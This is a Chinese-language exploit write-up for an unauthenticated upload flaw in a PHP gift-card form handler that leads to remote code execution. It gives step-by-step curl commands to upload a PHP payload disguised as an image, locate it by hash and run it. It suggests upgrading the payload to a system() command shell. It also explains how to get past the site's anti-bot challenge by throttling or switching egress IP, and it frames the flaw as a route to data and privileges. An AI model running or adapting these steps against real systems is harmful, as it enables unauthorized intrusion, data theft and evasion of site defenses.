# 前台卡表处理器 /php/scripts.php 未授权上传 .php → 上传目录可执行（命令执行）

## 前置条件
- 目标为 PHP 共享主机站点，前台有"提交卡表/礼品卡"表单，其后端处理器为 `/php/scripts.php`，上传落盘目录 `/php/uploads/cards/`。
- 不需认证、不需 Cookie，仅需普通浏览器 User-Agent。
- 本机代理/fake-ip 环境：`curl --noproxy '*'`（必要时 `--resolve <域名>:443:<源站IP>` 直连源站）。
- 请求节奏必须慢（连续快速请求会触发前置 openresty "One moment, please..." JS 反爬，静态与动态一并拦截）。间隔 ≥3s 或人工节流。

## 复现步骤（已实测）
### 1) 记基线（可选但建议，便于确认落地文件）
```
curl -s --noproxy '*' -A 'Mozilla/5.0' 'https://<TARGET>/php/uploads/cards/' -o before.html
```
200 + "Index of ..." AutoIndex 列表 → 目录可列，能观察落地文件。

### 2) 构造最小 PHP 载荷
```
printf '%s' '<?php echo "ARTEXOK:".PHP_VERSION; ?>' > ap.php
printf '\xff\xd8\xff\xe0 dummy jpeg' > ap.jpg # cardback 需要一张占位图
```

### 3) 上传（无认证）
```
B=BOUNDARY
curl -s --noproxy '*' -A 'Mozilla/5.0' -X POST 'https://<TARGET>/php/scripts.php' \
 -H "Content-Type: multipart/form-data; boundary=$B" \
 --data-binary $'--'$B$'\r\nContent-Disposition: form-data; name="cardform"\r\n\r\n1\r\n'\
$'--'$B$'\r\nContent-Disposition: form-data; name="cardname"\r\n\r\nARTEXTEST\r\n'\
$'--'$B$'\r\nContent-Disposition: form-data; name="amount"\r\n\r\n10\r\n'\
$'--'$B$'\r\nContent-Disposition: form-data; name="cardfront"; filename="ap.php"\r\nContent-Type: image/png\r\n\r\n'\
"$(cat ap.php)"$'\r\n'\
$'--'$B$'\r\nContent-Disposition: form-data; name="cardback"; filename="ap.jpg"\r\nContent-Type: image/jpeg\r\n\r\n'\
"$(cat ap.jpg)"$'\r\n--'$B'--\r\n'
```
期望：`200 {"status":"success","message":"...Processing... Validation will be completed within 24 hours."}`
（也可直接 `curl -F 'cardform=1' -F 'cardname=ARTEXTEST' -F 'amount=10' -F 'cardfront=@ap.php;type=image/png' -F 'cardback=@ap.jpg;type=image/jpeg' ...`）

### 4) 找落地文件名并执行
- 文件名 = **上传内容哈希**（同内容重复上传同名），前缀 `front_`，后缀原样保留 `.php`。可先用 `md5sum ap.php` 预测，或重新 GET `/php/uploads/cards/` 看新增的 `front_*.php`。
```
curl -s --noproxy '*' -A 'Mozilla/5.0' 'https://<TARGET>/php/uploads/cards/front_<hash>.php'
```
期望：`200` 正文 `ARTEXOK:8.2.35` → 任意 PHP 代码执行（可放 `system($_GET[c])` 升级为命令执行/shell）。

## 判据
- 上传返回 `{"status":"success"}`；
- 目录列表新增 `front_<hash>.php`（.php 未被改名/未加图片后缀 → 无扩展名校验）；
- GET 该 .php 回显 `ARTEXOK:<PHP版本>` → uploads 目录存在 PHP 解释器 → 链闭合。

## 失败常见原因
- 返回 "One moment, please..." 挑战页 → 触发 openresty 反爬，放慢重试或换出口 IP/带浏览器算 wsidchk 的 Cookie。
- GET 回源码原文（`<?php ...`）→ 该节点 uploads 不解析 PHP（换站点/换后缀试探 phtml/phar）。
- 404 → 目录名不是 `cards`（试 photos/receipts/uploaded）或哈希猜错（重新列目录取真实名）。
- 上传 200 但无文件 → 处理器可能真做了图片内容校验；本次目标未做校验。

## 旁证与局限
- 前序验证者遗留 `front_6aeacceff341a.php / front_6aeb8cb3e7e63.php / front_6aeb8ce170b99.phtml / front_6aeb8ce4d5fd0.svg`，佐证该面长期可用、多后缀均落盘。
- 同目标 `admin.php` 第 73 行语法错误恒 500（后台不可用）；`myquery` 参数校验口令被 PHP 8.2 SensitiveParameterValue 掩码，后台路线走不通——要拿数据/权限优先走本上传执行面。
